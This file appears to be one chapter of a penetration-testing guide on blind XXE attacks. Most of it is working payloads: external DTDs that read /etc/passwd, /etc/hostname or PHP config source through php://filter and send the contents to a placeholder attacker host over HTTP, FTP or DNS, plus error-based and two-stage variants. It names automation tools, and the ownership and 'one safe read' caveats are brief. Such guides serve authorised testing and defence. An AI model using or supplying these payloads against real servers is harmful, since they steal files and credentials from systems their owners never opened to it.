# Blind & Out-of-Band Exfiltration

Most real-world XXE is blind: the parser resolves externals but the app returns
nothing useful. This file is the machinery to turn that into data. Two families:
**OOB** (data leaves on a channel you control) and **error-based** (data comes back in
an error string). Both lean on **parameter entities** because only `%`-entities can
build new entities dynamically from a file's contents.

> Point every host at infrastructure you own. Prove with `/etc/hostname` (one line, no
> metachars) before attempting a multi-line/binary read.

---

## Why parameter entities, and the one hard rule

- A **general** entity (`&x;`) can hold a file's contents, but you can't make its
  *value* part of another declaration — so you can't build an exfil URL from it.
- A **parameter** entity (`%x;`) *can* appear inside the DTD and inside other
  declarations — so you can read a file into `%file;` and then declare
  `<!ENTITY % exfil SYSTEM 'http://you/?d=%file;'>`.
- ⚑ **The hard rule:** in the **internal** subset (the `[ … ]` in your injected
  `DOCTYPE`), a parameter entity reference is **not allowed inside a markup
  declaration**. So you cannot write the `<!ENTITY % exfil …%file;…>` line directly in
  the document. Two ways around it:
  1. **Host the logic in an external DTD** — the rule is relaxed in external subsets.
     This is the standard OOB pattern below.
  2. **Redefine an entity already declared in a local external DTD** — the local-DTD
     gadget (`05`), which needs no outbound traffic at all.

The `&#x25;` you'll see everywhere is a numeric char reference for `%`. It delays
expansion by one parsing pass so the inner `<!ENTITY % … >` is built at the right time.
`&#x26;#x25;` is `&#x25;` after one pass (i.e. `%` after two) — needed for the extra
nesting level in local-DTD gadgets.

---

## 1. Detection — confirm the parser reaches out

Send one of these and watch **Burp Collaborator** / **interactsh** for a DNS lookup +
HTTP hit ([PortSwigger](https://portswigger.net/web-security/xxe/blind)):

```xml
<!-- general entity -->
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://‹YOUR-ID›.‹COLLAB›/g"> ]>
<foo>&xxe;</foo>

<!-- parameter entity (use when the general one is silent) -->
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://‹YOUR-ID›.‹COLLAB›/p"> %xxe; ]>
```

- A **DNS-only** hit (no HTTP) still proves XXE — egress HTTP may be firewalled but
  resolution leaks. Plan DNS exfil (§4) if so.
- Tag the path per injection point (`/p?loc=saml-issuer`) so a late async fire tells
  you which surface is vulnerable.

## 2. HTTP exfiltration via a hosted external DTD ★

The canonical blind read. Target payload:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://‹YOUR-HOST›/x.dtd"> %xxe; ]>
<foo>bar</foo>
```

Hosted `http://‹YOUR-HOST›/x.dtd`:

```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://‹YOUR-HOST›/?d=%file;'>">
%eval;
%exfil;
```

Flow: `%xxe;` loads your DTD → `%file;` reads the file → `%eval;` *declares* `%exfil;`
whose URL embeds `%file;` → `%exfil;` fires the request carrying the data
([PortSwigger](https://portswigger.net/web-security/xxe/blind)). Read the data off your
web log, URL-decoded.

## 3. FTP exfil — for newlines, `<`/`&`, and binary ★

`/etc/passwd` has newlines; many parsers reject them in an HTTP `SYSTEM` URL and the
read silently fails. **FTP tolerates them.** Run a tiny FTP responder
(`xxeftp`/`xxeserv`, or the classic `230-OOB` Python server) on `‹YOUR-HOST›:2121`:

Hosted DTD:
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'ftp://‹YOUR-HOST›:2121/%file;'>">
%eval;
%exfil;
```

The parser opens an FTP control connection and sends the (multi-line) filename; your
fake server logs each line. This is the go-to when HTTP exfil truncates at the first
newline.

## 4. DNS-only exfil — when inbound HTTP/FTP is blocked

Egress may allow only DNS. Leak short values as a subdomain label (DNS labels ≤63
chars, no newlines — base32/hex a short secret or read `/etc/hostname`):

```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://%file;.‹YOUR-ID›.‹COLLAB›/'>">
%eval;
%exfil;
```

The DNS resolution of `‹hostname›.‹id›.‹collab›` carries the value even if the HTTP
request never completes. For longer data you need chunking (XXEinjector automates
this).

## 5. php://filter base64 OOB — the universal PHP blind read ★

Base64-encode the file *before* it hits the URL, so newlines and `<`/`&` become safe:

```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/var/www/config.php">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://‹YOUR-HOST›/?d=%file;'>">
%eval;
%exfil;
```

Decode the received `d=` param with base64. This reads **source code** (which would
otherwise break XML) and binary config. On PHP targets, reach for this first.

## 6. Error-based OOB-less exfil (hosted DTD)

Egress fully blocked but the app returns parser errors? Route the file into a
**nonexistent path** and read it from the exception
([PortSwigger](https://portswigger.net/web-security/xxe/blind)):

Hosted DTD:
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

Target error: `java.io.FileNotFoundException: /nonexistent/root:x:0:0:…`. The file
contents ride in the path. If you can't even host a DTD, use the **local-DTD gadget**
(`05`) — zero outbound traffic.

## 7. Two-stage / length-limited injection

If the injection point caps length, keep the inline part tiny and chain:

```xml
<!-- inline (short) --> <!DOCTYPE f [<!ENTITY % s SYSTEM "http://‹YOUR-HOST›/1.dtd">%s;]>
```
```xml
<!-- 1.dtd --> <!ENTITY % s2 SYSTEM "http://‹YOUR-HOST›/2.dtd"> %s2;
<!-- 2.dtd --> (the full file-read + exfil machinery from §2/§3)
```

## 8. Hosting the DTD / OOB infra (quick)

- **Collaborator / interactsh** for detection and DNS/HTTP capture.
- A plain web server (`python3 -m http.server`) to serve `x.dtd` and log exfil
  params — but it won't capture multi-line FTP data.
- **FTP:** `xxeftp`, `xxeserv`, or `lc/230-OOB`.
- **XXEinjector** automates hosting, FTP exfil, chunked reads, and directory
  enumeration (`09`).
- ⚑ Serve the DTD over the scheme the target allows — if HTTP egress is blocked you may
  need to host the DTD somewhere the target *can* reach (rare) or fall back to the
  local-DTD gadget.

---

## Blind-XXE field notes

- **Try `%` before giving up on `&`.** General-entity resolution is often disabled
  while parameter/DTD processing stays on.
- **Pick the read target for the channel:** `/etc/hostname` for HTTP/DNS proofs;
  `php://filter` base64 or FTP for anything with newlines/binary.
- **Watch for delayed fires.** Imports, queues, and SAML may resolve minutes later;
  keep your listener up and tag paths per surface.
- **One safe read is enough for a report.** Demonstrate the primitive on a proof file;
  don't bulk-exfiltrate real data.
